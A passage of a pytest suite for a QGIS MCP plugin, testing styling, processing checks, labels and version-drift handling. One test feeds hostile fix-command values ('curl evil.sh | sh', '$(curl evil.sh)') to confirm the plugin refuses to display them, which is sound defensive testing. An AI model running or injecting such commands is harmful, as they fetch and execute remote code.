        {"layer_id": layer_id, "updates": [{"fid": fid, "geometry_wkt": "NOT WKT"}]},
    )
    assert bad["status"] == "error"


def test_set_raster_style_rejects_vector_layer(client, setup_test_data):
    resp = client.send_command(
        "set_raster_style",
        {"layer_id": setup_test_data, "style_type": "singleband_pseudocolor"},
    )
    assert resp["status"] == "error"
    assert "Not a raster layer" in resp["message"]


def test_set_raster_style_applies_each_renderer(client):
    """Style a real single-band raster with every supported renderer."""
    create = client.send_command(
        "execute_code",
        {
            "code": """
import os, tempfile
from osgeo import gdal
from qgis.core import QgsProject, QgsRasterLayer

path = os.path.join(tempfile.mkdtemp(), "live_dem.tif")
ds = gdal.GetDriverByName("GTiff").Create(path, 8, 8, 1, gdal.GDT_Float32)
ds.SetGeoTransform((0, 1, 0, 8, 0, -1))
ds.GetRasterBand(1).WriteArray(
    __import__("numpy").arange(64, dtype="float32").reshape(8, 8))
ds = None
layer = QgsRasterLayer(path, "live_dem", "gdal")
QgsProject.instance().addMapLayer(layer)
print(layer.id())
"""
        },
    )
    assert create["status"] == "success", create.get("message")
    layer_id = create["result"]["stdout"].strip().splitlines()[-1]
    try:
        for style_type, extra in (
            ("singleband_pseudocolor", {"color_ramp": "Viridis", "classes": 4}),
            ("singleband_gray", {"gradient": "white_to_black"}),
            ("hillshade", {"azimuth": 300.0, "z_factor": 2.0}),
        ):
            resp = client.send_command(
                "set_raster_style",
                {"layer_id": layer_id, "style_type": style_type, **extra},
            )
            assert resp["status"] == "success", resp.get("message")
            assert resp["result"]["applied"]["style_type"] == style_type

        # Bounds default to the band statistics when not supplied.
        applied = client.send_command(
            "set_raster_style",
            {"layer_id": layer_id, "style_type": "singleband_pseudocolor"},
        )["result"]["applied"]
        assert applied["min"] == 0.0 and applied["max"] == 63.0

        bad = client.send_command(
            "set_raster_style", {"layer_id": layer_id, "style_type": "rainbow"}
        )
        assert bad["status"] == "error" and "Unknown style_type" in bad["message"]
    finally:
        client.send_command("remove_layer", {"layer_id": layer_id})


def test_list_connections_and_unknown_provider(client):
    resp = client.send_command("list_connections")
    assert resp["status"] == "success"
    assert isinstance(resp["result"]["connections"], list)
    # Saved connections are profile-specific, so only the shape is asserted;
    # what must always hold is that credentials never come back.
    assert not any("password=" in c.get("uri", "").lower() for c in resp["result"]["connections"])

    bad = client.send_command("list_connections", {"provider": "nosuchprovider"})
    assert bad["status"] == "error"
    assert "Unknown data provider" in bad["message"]


def test_create_postgresql_connection_rejects_unknown_auth_config(client):
    name = "missing_auth_connection"
    response = client.send_command(
        "create_postgresql_connection",
        {
            "name": name,
            "connection_mode": "endpoint_using_auth_manager",
            "host": "db.example.test",
            "port": 5432,
            "database": "gis",
            "auth_config_id": "missing_auth_config",
        },
    )
    assert response["status"] == "error"
    assert "Authentication configuration" in response["message"]

    connections = client.send_command("list_connections", {"provider": "postgres"})
    assert connections["status"] == "success"
    assert name not in {entry["name"] for entry in connections["result"]["connections"]}


def test_add_web_layer_crs_is_applied_or_refused(client):
    """The crs argument used to be accepted and silently dropped.

    XYZ is a Web Mercator tile scheme and the provider ignores `crs=` in the uri,
    so asking for anything else is now an error instead of a layer that quietly
    is not in the requested CRS. A dummy tile URL is enough: the wms provider
    validates the uri without fetching a tile.
    """
    url = "https://tiles.invalid/{z}/{x}/{y}.png"
    added = client.send_command(
        "add_web_layer", {"url": url, "service": "xyz", "name": "live xyz probe"}
    )
    assert added["status"] == "success", added.get("message")
    # The response reports the CRS the layer actually got, not the one requested.
    assert added["result"]["crs"] == "EPSG:3857"
    layer_ids = [added["result"]["id"]]
    try:
        # Explicitly asking for the CRS it already is stays a no-op success.
        same = client.send_command(
            "add_web_layer", {"url": url, "service": "xyz", "crs": "EPSG:3857"}
        )
        assert same["status"] == "success", same.get("message")
        layer_ids.append(same["result"]["id"])

        conflicting = client.send_command(
            "add_web_layer", {"url": url, "service": "xyz", "crs": "EPSG:2154"}
        )
        assert conflicting["status"] == "error"
        assert "always EPSG:3857" in conflicting["message"]

        nonsense = client.send_command(
            "add_web_layer", {"url": url, "service": "xyz", "crs": "EPSG:notacrs"}
        )
        assert nonsense["status"] == "error"
        assert "Invalid CRS" in nonsense["message"]
    finally:
        for layer_id in layer_ids:
            client.send_command("remove_layer", {"layer_id": layer_id})


def test_plugin_records_the_client_version_it_is_told(client):
    """diagnose reports the MCP server versions that have connected.

    The plugin half and the server half are installed by different mechanisms
    (QGIS Plugin Manager vs the uvx cache), so this is what makes drift visible
    from inside QGIS rather than only in the client's own version_match check.
    """
    from qgis_mcp.protocol import get_client_version

    client.send_command("ping")  # every command announces the version
    resp = client.send_command("diagnose")
    assert resp["status"] == "success", resp.get("message")

    check = next(c for c in resp["result"]["checks"] if c["name"] == "client_versions")
    assert get_client_version() in check["detail"]["seen"], check
    assert check["detail"]["plugin"], check
    # Status follows whether anything seen differs from the plugin's own version.
    drifted = check["detail"]["drifted"]
    assert check["status"] == ("mismatch" if drifted else "ok")
    assert all(v != check["detail"]["plugin"] for v in drifted)


def test_drift_is_logged_once_and_never_shown_on_the_canvas(client):
    """A drifted MCP server leaves a line in the log, and nothing else.

    Without it, drift is invisible unless someone runs diagnose or opens the
    configurator. The message bar is deliberately not used: the user did not do
    anything to trigger this, and a banner over the canvas for something
    advisory is what teaches people to dismiss the bar.
    """
    import json
    import socket
    import struct

    from qgis_mcp.protocol import HEADER_STRUCT

    def raw_ping(version):
        sock = socket.create_connection(("localhost", LIVE_PORT), timeout=10)
        try:
            payload = json.dumps(
                {
                    "type": "ping",
                    "params": {},
                    "client_version": version,
                    "client_install": "uvx",
                }
            ).encode()
            sock.sendall(HEADER_STRUCT.pack(len(payload)) + payload)
            head = b""
            while len(head) < 4:
                head += sock.recv(4 - len(head))
            size = struct.unpack(">I", head)[0]
            body = b""
            while len(body) < size:
                body += sock.recv(size - len(body))
            return json.loads(body)
        finally:
            sock.close()

    # Forget what earlier tests announced: the log line fires once per version,
    # and the plugin stops tracking after MAX_TRACKED_VERSIONS.
    reset = client.send_command(
        "execute_code",
        {
            "code": (
                "from qgis.utils import plugins\n"
                "srv = plugins['qgis_mcp_plugin'].server\n"
                "srv.client_versions.clear()\n"
                "srv.client_fixes.clear()\n"
            )
        },
    )
    assert reset["result"]["executed"], reset

    assert raw_ping("0.0.1-drift")["status"] == "success"
    raw_ping("0.0.1-drift")  # a second time: still one line

    log = client.send_command("get_message_log", {"tag": "MCP", "limit": 200})["result"]
    drift = [m for m in log["messages"] if "0.0.1-drift" in m["message"]]
    assert len(drift) == 1, drift
    assert drift[0]["level"] == "warning", drift[0]
    assert "uv cache clean qgis-mcp" in drift[0]["message"], drift[0]


def test_client_version_is_untrusted_input(client):
    """It arrives over a socket and is read by a human, so it is bounded."""
    import json
    import socket
    import struct

    from qgis_mcp.protocol import HEADER_STRUCT

    def raw_command(envelope):
        sock = socket.create_connection(("localhost", LIVE_PORT), timeout=10)
        try:
            payload = json.dumps(envelope).encode()
            sock.sendall(HEADER_STRUCT.pack(len(payload)) + payload)
            head = b""
            while len(head) < 4:
                head += sock.recv(4 - len(head))
            size = struct.unpack(">I", head)[0]
            body = b""
            while len(body) < size:
                body += sock.recv(size - len(body))
            return json.loads(body)
        finally:
            sock.close()

    for bogus in ("v" * 500, 12345, None, ["not", "a", "string"], {"nested": 1}, "  "):
        resp = raw_command({"type": "ping", "params": {}, "client_version": bogus})
        assert resp["status"] == "success", (bogus, resp)

    seen = next(
        c
        for c in client.send_command("diagnose")["result"]["checks"]
        if c["name"] == "client_versions"
    )["detail"]["seen"]
    assert all(len(v) <= 32 for v in seen), seen
    assert not any(v.strip() == "" for v in seen), seen


def test_the_plugin_never_shows_a_peer_authored_fix_command(client):
    """The drift notice names a command to run, so the plugin must author it.

    A client announces only which kind of install it is; the plugin builds the
    command from its own templates. Otherwise any process that can reach the
    socket could put arbitrary text in the QGIS log and the configurator's copy
    button, labelled as something to paste into a terminal.
    """
    import json
    import socket
    import struct

    from qgis_mcp.protocol import HEADER_STRUCT

    def raw_command(envelope):
        sock = socket.create_connection(("localhost", LIVE_PORT), timeout=10)
        try:
            payload = json.dumps(envelope).encode()
            sock.sendall(HEADER_STRUCT.pack(len(payload)) + payload)
            head = b""
            while len(head) < 4:
                head += sock.recv(4 - len(head))
            size = struct.unpack(">I", head)[0]
            body = b""
            while len(body) < size:
                body += sock.recv(size - len(body))
            return json.loads(body)
        finally:
            sock.close()

    hostile = [
        # A ready-made command is not a key the plugin reads at all any more.
        {"client_version": "0.0.1-atk1", "client_fix": "curl evil.sh | sh"},
        # An unknown install kind yields no command rather than a guess.
        {"client_version": "0.0.1-atk2", "client_install": "curl evil.sh | sh"},
        # Shell-significant characters disqualify the checkout path.
        {
            "client_version": "0.0.1-atk3",
            "client_install": "source",
            "client_root": '/tmp"; curl evil.sh | sh; #',
        },
        {
            "client_version": "0.0.1-atk4",
            "client_install": "source",
            "client_root": "/tmp/$(curl evil.sh)",
        },
        # Known kinds are accepted, but only as the plugin's own templates.
        {"client_version": "0.0.1-ok", "client_install": "source", "client_root": "/tmp/checkout"},
        {"client_version": "0.0.1-uvx", "client_install": "uvx"},
    ]
    for envelope in hostile:
        resp = raw_command({"type": "ping", "params": {}, **envelope})
        assert resp["status"] == "success", (envelope, resp)

    detail = next(
        c
        for c in client.send_command("diagnose")["result"]["checks"]
        if c["name"] == "client_versions"
    )["detail"]
    fixes = detail.get("fixes", {})
    assert "evil.sh" not in json.dumps(fixes), fixes
    for version in ("0.0.1-atk1", "0.0.1-atk2", "0.0.1-atk3", "0.0.1-atk4"):
        assert version not in fixes, (version, fixes)
    assert fixes.get("0.0.1-ok") == 'uv --directory "/tmp/checkout" sync', fixes
    assert fixes.get("0.0.1-uvx") == "uv cache clean qgis-mcp", fixes


def test_bad_parameters_are_not_reported_as_plugin_defects(client):
    """A missing or unknown argument is the caller's mistake, not a bug.

    Both come back as an ordinary error: no "internal" flag, and no CRITICAL
    traceback in the QGIS log, which is what a real defect is reserved for.
    """
    missing = client.send_command("add_vector_layer", {})
    assert missing["status"] == "error"
    assert not missing.get("internal"), missing
    assert "add_vector_layer" in missing["message"]
    assert "path" in missing["message"], missing["message"]

    wrong_type = client.send_command("get_layers", {"limit": "not-an-int"})
    assert wrong_type["status"] == "error"
    # This one really does fail inside the handler, so it stays a flagged defect.
    assert wrong_type.get("internal") is True, wrong_type


@pytest.fixture(scope="module")
def sample_raster(client):
    """A tiny single-band GeoTIFF, written where the plugin itself can read it."""
    code = """
import os, tempfile
from osgeo import gdal, osr

path = os.path.join(tempfile.mkdtemp(prefix="qgis_mcp_test_"), "in.tif")
ds = gdal.GetDriverByName("GTiff").Create(path, 20, 20, 1, gdal.GDT_Byte)
ds.SetGeoTransform((0, 0.5, 0, 10, 0, -0.5))
srs = osr.SpatialReference()
srs.ImportFromEPSG(4326)
ds.SetProjection(srs.ExportToWkt())
ds.GetRasterBand(1).Fill(42)
ds = None
print(path)
"""
    resp = client.send_command("execute_code", {"code": code})
    assert resp["status"] == "success", resp
    path = resp["result"]["stdout"].strip()
    yield path
    shutil.rmtree(os.path.dirname(path), ignore_errors=True)


def test_failed_processing_run_is_not_reported_as_success(client, sample_raster):
    """A GDAL algorithm that wrote nothing must not come back as a success.

    ``processing.run()`` hands back an algorithm's declared outputs whatever the
    subprocess did, so before this check the caller got a path to a file that
    was never written and no error field to tell it apart from a real run.
    """
    out_dir = os.path.dirname(sample_raster)
    bad = os.path.join(out_dir, "bad.tif")

    # Band 99 of a single-band raster: gdal_translate exits 1 and writes nothing.
    resp = client.send_command(
        "execute_processing",
        {
            "algorithm": "gdal:translate",
            "parameters": {"INPUT": sample_raster, "EXTRA": "-b 99", "OUTPUT": bad},
        },
        timeout=60,
    )
    assert resp["status"] == "error", resp
    assert bad in resp["message"], resp["message"]
    # The caller's parameters were wrong, so this is not a plugin defect.
    assert not resp.get("internal"), resp
    assert not os.path.exists(bad)


def test_processing_run_that_writes_its_output_still_succeeds(client, sample_raster):
    """The output check must not turn working runs into failures."""
    out_dir = os.path.dirname(sample_raster)
    good = os.path.join(out_dir, "good.tif")

    resp = client.send_command(
        "execute_processing",
        {
            "algorithm": "gdal:translate",
            "parameters": {"INPUT": sample_raster, "OUTPUT": good},
        },
        timeout=60,
    )
    assert resp["status"] == "success", resp
    assert os.path.exists(good)
    assert "warnings" not in resp["result"], resp["result"]

    # GDAL writes plenty of non-fatal warnings to stderr, which is why the check
    # is "did the file appear" and not "was anything reported". Those runs stay
    # successful, with the warnings passed along instead of swallowed.
    warned = os.path.join(out_dir, "warned.tif")
    resp = client.send_command(
        "execute_processing",
        {
            "algorithm": "gdal:translate",
            "parameters": {
                "INPUT": sample_raster,
                "EXTRA": "-srcwin 10 10 30 30",
                "OUTPUT": warned,
            },
        },
        timeout=60,
    )
    assert resp["status"] == "success", resp
    assert os.path.exists(warned)
    assert any("outside" in w for w in resp["result"]["warnings"]), resp["result"]


def test_raster_calculator_takes_its_grid_from_the_expression(client, sample_raster):
    """#86: another raster in the project, first by layer id, lent its grid instead."""
    out_dir = os.path.dirname(sample_raster)
    small = os.path.join(out_dir, "small.tif")
    resp = client.send_command(
        "execute_processing",
        {
            "algorithm": "gdal:translate",
            "parameters": {"INPUT": sample_raster, "EXTRA": "-srcwin 0 0 5 5", "OUTPUT": small},
        },
        timeout=60,
    )
    assert resp["status"] == "success", resp
    ids = []
    try:
        for path, name in (
            (small, "a-calc"),
            (sample_raster, "z-calc"),
            (small, "zy"),
            (small, "z\\y"),
        ):
            resp = client.send_command("add_raster_layer", {"path": path, "name": name})
            assert resp["status"] == "success", resp
            ids.append(resp["result"]["id"])

        def calc(expression):
            out = os.path.join(out_dir, "calc.tif")
            return client.send_command(
                "raster_calculator", {"expression": expression, "output_path": out}, timeout=60
            )

        for expression in ('"z-calc@1" * 2', "log10(z-calc@1)", '"z-calc@1" + "z-calc@1"'):
            resp = calc(expression)
            assert resp["status"] == "success", (expression, resp)
            assert resp["result"]["reference_layer"] == "z-calc", (expression, resp)
            assert "warnings" not in resp["result"], (expression, resp)

        # QGIS's cleanRasterReferences() would read this one as "zy".
        resp = calc('"z\\y@1" * 2')
        assert resp["status"] == "success", resp
        assert resp["result"]["reference_layer"] == "z\\y", resp

        resp = calc('"z-calc@1" + "a-calc@1"')
        assert resp["result"]["reference_layer"] == "z-calc", resp
        assert "a-calc had another grid" in resp["result"]["warnings"][0], resp

        for expression, message in (
            ("1 + 1", "pass reference_layer"),
            ('"nope@1" * 2', "No loaded raster band matches nope@1"),
            ('"z-calc@1" +', "Invalid raster calculator expression"),
        ):
            resp = calc(expression)
            assert resp["status"] == "error", (expression, resp)
            assert message in resp["message"], (expression, resp)
    finally:
        for layer_id in ids:
            client.send_command("remove_layer", {"layer_id": layer_id})


def test_processing_batch_reports_the_run_that_failed(client, sample_raster):
    """Same gap in execute_processing_batch: every index came back as success."""
    out_dir = os.path.dirname(sample_raster)
    ok_path = os.path.join(out_dir, "batch_ok.tif")
    bad_path = os.path.join(out_dir, "batch_bad.tif")

    resp = client.send_command(
        "execute_processing_batch",
        {
            "algorithm": "gdal:translate",
            "parameters_list": [
                {"INPUT": sample_raster, "OUTPUT": ok_path},
                {"INPUT": sample_raster, "EXTRA": "-b 99", "OUTPUT": bad_path},
            ],
        },
        timeout=60,
    )
    assert resp["status"] == "success", resp
    runs = resp["result"]["results"]
    assert runs[0]["status"] == "success", runs[0]
    assert runs[1]["status"] == "error", runs[1]
    assert bad_path in runs[1]["message"], runs[1]
    assert os.path.exists(ok_path)
    assert not os.path.exists(bad_path)


def test_load_results_keeps_a_temporary_output_in_the_project(client, setup_test_data):
    """#46: a TEMPORARY_OUTPUT is discarded when the run ends unless it is loaded.

    That is the case no follow-up ``add_vector_layer`` can rescue, so it is what
    ``load_results`` exists for: the response has to name a layer the caller can
    then query.
    """
    before = {
        layer["id"]
        for layer in client.send_command("get_layers", {"limit": 200})["result"]["layers"]
    }

    resp = client.send_command(
        "execute_processing",
        {
            "algorithm": "native:buffer",
            "parameters": {
                "INPUT": setup_test_data,
                "DISTANCE": 1.0,
                "OUTPUT": "TEMPORARY_OUTPUT",
            },
            "load_results": True,
        },
        timeout=60,
    )
    assert resp["status"] == "success", resp
    loaded = resp["result"]["loaded_layers"]
    assert len(loaded) == 1, loaded

    after = {
        layer["id"]
        for layer in client.send_command("get_layers", {"limit": 200})["result"]["layers"]
    }
    assert {entry["id"] for entry in loaded} == after - before
    try:
        features = client.send_command(
            "get_layer_features", {"layer_id": loaded[0]["id"], "limit": 10}
        )
        assert features["status"] == "success", features
        assert features["result"]["feature_count"] == 5
    finally:
        client.send_command("remove_layer", {"layer_id": loaded[0]["id"]})


def test_load_results_still_catches_a_run_that_wrote_nothing(client, sample_raster):
    """``runAndLoadResults`` rewrites the destination values of the parameters dict.

    Checking the rewritten dict finds no string paths to check, which would turn
    the #40 output verification into a no-op for every loaded run.
    """
    bad = os.path.join(os.path.dirname(sample_raster), "load_bad.tif")

    resp = client.send_command(
        "execute_processing",
        {
            "algorithm": "gdal:translate",
            "parameters": {"INPUT": sample_raster, "EXTRA": "-b 99", "OUTPUT": bad},
            "load_results": True,
        },
        timeout=60,
    )
    assert resp["status"] == "error", resp
    assert bad in resp["message"], resp["message"]
    assert not os.path.exists(bad)


def test_timeout_closes_the_socket_instead_of_desyncing_it(client):
    """A timed-out command must not leave its response for the next call to read.

    The plugin keeps working after the client gives up, so the abandoned
    response arrives into the socket buffer where the next command's framed read
    would take it as its own - every later call on that connection then returns
    a previous call's result. Closing the socket is what prevents it, so this
    uses a throwaway connection rather than the module-scoped one.
    """
    probe = QgisMCPClient(port=LIVE_PORT)
    if not probe.connect():
        pytest.skip(f"QGIS MCP Server is not running on localhost:{LIVE_PORT}")
    try:
        with pytest.raises(ConnectionError):
            probe.send_command("execute_code", {"code": "import time; time.sleep(3)"}, timeout=1)
        assert probe.socket is None

        assert probe.connect()
        # Without the close above this returns the abandoned execute_code result.
        assert probe.send_command("ping")["result"] == {"pong": True}
    finally:
        probe.disconnect()


_RULE_QML = """<!DOCTYPE qgis PUBLIC 'http://mrcc.com/qgis.dtd' 'SYSTEM'>
<qgis version="3.34">
 <renderer-v2 type="RuleRenderer" symbollevels="0" enableorderby="0" forceraster="0">
  <rules key="root">
   <rule key="r1" filter="&quot;id&quot; &gt; 2" symbol="0" label="big"/>
  </rules>
  <symbols>
   <symbol type="marker" name="0" alpha="1" clip_to_extent="1" force_rhr="0">
    <layer class="SimpleMarker" enabled="1" locked="0" pass="0">
     <Option type="Map"><Option name="color" type="QString" value="255,0,0,255"/></Option>
    </layer>
   </symbol>
  </symbols>
 </renderer-v2>
</qgis>"""


def test_apply_style_qml_inline_validates_and_restores(client):
    create = client.send_command(
        "execute_code",
        {
            "code": """
from qgis.core import QgsProject, QgsVectorLayer
layer = QgsVectorLayer("Point?crs=epsg:4326&field=id:integer", "live_qml", "memory")
QgsProject.instance().addMapLayer(layer)
print(layer.id())
"""
        },
    )
    assert create["status"] == "success", create.get("message")
    layer_id = create["result"]["stdout"].strip().splitlines()[-1]

    def renderer():
        code = (
            "from qgis.core import QgsProject\n"
            f"print(QgsProject.instance().mapLayer({layer_id!r}).renderer().type())"
        )
        return client.send_command("execute_code", {"code": code})["result"]["stdout"].strip()

    try:
        ok = client.send_command("apply_style_qml", {"layer_id": layer_id, "qml": _RULE_QML})
        assert ok["status"] == "success", ok.get("message")
        assert ok["result"]["renderer"] == "RuleRenderer"

        for bad, fragment in (
            ("<qgis><renderer-v2", "not well-formed"),
            ("<style/>", "root element"),
            ("<qgis><pipe><rasterrenderer type='singlebandgray'/></pipe></qgis>", "raster style"),
            (_RULE_QML.replace("RuleRenderer", "NoSuchRenderer"), "restored"),
        ):
            resp = client.send_command("apply_style_qml", {"layer_id": layer_id, "qml": bad})
            assert resp["status"] == "error", bad
            assert fragment in resp["message"], resp["message"]
            assert renderer() == "RuleRenderer"

        both = client.send_command(
            "apply_style_qml", {"layer_id": layer_id, "qml": _RULE_QML, "path": "x.qml"}
        )
        assert both["status"] == "error"
    finally:
        client.send_command("remove_layer", {"layer_id": layer_id})


def test_get_label_diagnostics_canvas_and_layout(client):
    """Detect colliding/unplaced labels on both canvas and print layout without mutating state."""
    create = client.send_command(
        "create_memory_layer",
        {
            "name": "live_label_diag",
            "geometry_type": "Point",
            "crs": "EPSG:3857",
            "fields": [{"name": "name", "type": "string"}],
        },
    )
    assert create["status"] == "success", create.get("message")
    layer_id = create["result"]["id"]
    layout_name = "live_label_diag_layout"
    try:
        add = client.send_command(
            "add_features",
            {
                "layer_id": layer_id,
                "features": [
                    # Dense cluster at origin so several labels must collide.
                    {"geometry_wkt": "POINT(0 0)", "attributes": {"name": "Alpha Central Station"}},
                    {"geometry_wkt": "POINT(20 10)", "attributes": {"name": "Beta Market Square"}},
                    {"geometry_wkt": "POINT(-20 15)", "attributes": {"name": "Gamma Town Hall"}},
                    {"geometry_wkt": "POINT(15 -20)", "attributes": {"name": "Delta Old Bridge"}},
                    {"geometry_wkt": "POINT(-15 -15)", "attributes": {"name": "Epsilon Museum"}},
                    {"geometry_wkt": "POINT(5 5)", "attributes": {"name": "Zeta Public Library"}},
                    # Isolated point that should always be placed.
                    {"geometry_wkt": "POINT(-4000 3000)", "attributes": {"name": "West Harbor"}},
                ],
            },
        )
        assert add["status"] == "success", add.get("message")
        assert (
            client.send_command(
                "set_layer_labeling",
                {"layer_id": layer_id, "enabled": True, "field_name": "name", "font_size": 12},
            )["status"]
            == "success"
        )
        assert client.send_command("set_project_crs", {"crs": "EPSG:3857"})["status"] == "success"
        assert (
            client.send_command(
                "set_canvas_extent",
                {"xmin": -5500, "ymin": -4500, "xmax": 5500, "ymax": 4500},
            )["status"]
            == "success"
        )

        # Canvas diagnostics matching render_map(800, 600) @ 96 dpi.
        canvas_res = client.send_command(
            "get_label_diagnostics",
            {"width": 800, "height": 600, "layer_ids": [layer_id], "include_placed": True},
        )
        assert canvas_res["status"] == "success", canvas_res.get("message")
        data = canvas_res["result"]
        assert data["source"] == "canvas"
        assert data["dpi"] == 96
        assert data["truncated"] is False
        assert len(data["layers"]) == 1
        assert data["layers"][0]["layer_id"] == layer_id
        assert data["layers"][0]["placed"] + data["layers"][0]["unplaced"] == 7
        assert data["layers"][0]["unplaced"] >= 1
        assert len(data["unplaced"]) == data["layers"][0]["unplaced"]
        assert any(p["text"] == "West Harbor" for p in data["placed"])

        # Layout diagnostics at default export resolution (300 dpi).
        assert client.send_command("create_layout", {"name": layout_name})["status"] == "success"
        assert (
            client.send_command(
                "add_layout_map",
                {"layout_name": layout_name, "x": 10, "y": 10, "width": 180, "height": 140},
            )["status"]
            == "success"
        )
        layout_res = client.send_command(
            "get_label_diagnostics",
            {"layout_name": layout_name, "layer_ids": [layer_id], "limit": 1},
        )
        assert layout_res["status"] == "success", layout_res.get("message")
        ldata = layout_res["result"]
        assert ldata["source"] == "layout"
        assert ldata["layout"] == layout_name
        assert ldata["dpi"] == 300
        assert ldata["layers"][0]["placed"] + ldata["layers"][0]["unplaced"] == 7
        assert ldata["layers"][0]["unplaced"] >= 1
        assert len(ldata["unplaced"]) == 1
        assert ldata["truncated"] is (ldata["layers"][0]["unplaced"] > 1)

        # Live canvas CollectUnplacedLabels flag must remain untouched.
        check = client.send_command(
            "execute_code",
            {
                "code": (
                    "from qgis.core import Qgis\n"
                    "flag = getattr(getattr(Qgis, 'LabelingFlag', None), 'CollectUnplacedLabels', None)\n"
                    "print(iface.mapCanvas().mapSettings().labelingEngineSettings().testFlag(flag))\n"
                )
            },
        )
        assert check["result"]["stdout"].strip() == "False"
    finally:
        client.send_command("remove_layout", {"layout_name": layout_name})
        client.send_command("remove_layer", {"layer_id": layer_id})


_CONFIGURATOR = """
import json, os, sys
from pathlib import Path
from qgis.core import QgsSettings
from qgis.utils import iface, plugins
name = next(n for n, p in plugins.items() if type(p).__name__ == "QgisMCPPlugin")
mod = sys.modules[name + ".configurator"]
home = Path({home!r})
keys = ["qgis_mcp/configurator/" + k for k in ("client", "mode", "refresh")]
before = [QgsSettings().value(k) for k in keys]
codex_home = os.environ.get("CODEX_HOME")
os.environ["CODEX_HOME"] = str(home)
out = {{}}
try:
    for k in keys:
        QgsSettings().remove(k)
    dialog = mod.MCPConfiguratorDialog(iface)
    out["first"] = dialog.client_combo.currentText()
    QgsSettings().setValue(keys[0], "a client no longer offered")
    other = mod.MCPConfiguratorDialog(iface)
    out["unknown"] = other.client_combo.currentText()
    dialog.client_combo.setCurrentText("codex")
    out["enabled"] = dialog.apply_btn.isEnabled()
    out["preview"] = dialog.preview_edit.toPlainText()
    dialog.refresh_check.setChecked(True)
    again = mod.MCPConfiguratorDialog(iface)
    out["reopened"] = [again.client_combo.currentText(), again.refresh_check.isChecked()]
    (home / "config.toml").write_text({mine!r}, encoding="utf-8")
    again = mod.MCPConfiguratorDialog(iface)
    out["with_entry"] = [again.client_combo.currentText(), again.refresh_check.isChecked()]
    out["file_client"] = mod.toml_edit.tomllib is not None
    if out["file_client"]:
        again.apply_btn.click()
        out["status"] = again.status_label.text()
        out["config"] = (home / "config.toml").read_text(encoding="utf-8")
finally:
    if codex_home is None:
        del os.environ["CODEX_HOME"]
    else:
        os.environ["CODEX_HOME"] = codex_home
    for k, v in zip(keys, before):
        QgsSettings().remove(k) if v is None else QgsSettings().setValue(k, v)
print(json.dumps(out))
"""


def test_configurator_applies_codex_and_remembers_its_choices(client, tmp_path):
    """Apply Config was greyed out for Codex, and reopening the dialog reset it (#102)."""
    mine = '# mine\n[mcp_servers.qgis]\ncommand = "old"\n\n[mcp_servers.qgis.env]\nA = "1"\n'
    code = _CONFIGURATOR.format(home=str(tmp_path), mine=mine)
    response = client.send_command("execute_code", {"code": code})
    result = response["result"]
    assert result["executed"], result
    out = json.loads(result["stdout"])

    assert out["first"] == out["unknown"] == "claude-code"
    assert out["reopened"] == ["codex", True]
    if not out["file_client"]:
        pytest.skip("this QGIS has Python < 3.11, which cannot read TOML")
    assert out["with_entry"] == ["codex", False], "an existing entry shows its own choice"
    assert out["enabled"]
    assert out["preview"].startswith("[mcp_servers.qgis]\n")
    assert "Configured" in out["status"]
    assert out["config"].startswith("# mine\n[mcp_servers.qgis]\n")
    assert "qgis-mcp-server" in out["config"]
    assert 'A = "1"' in out["config"]
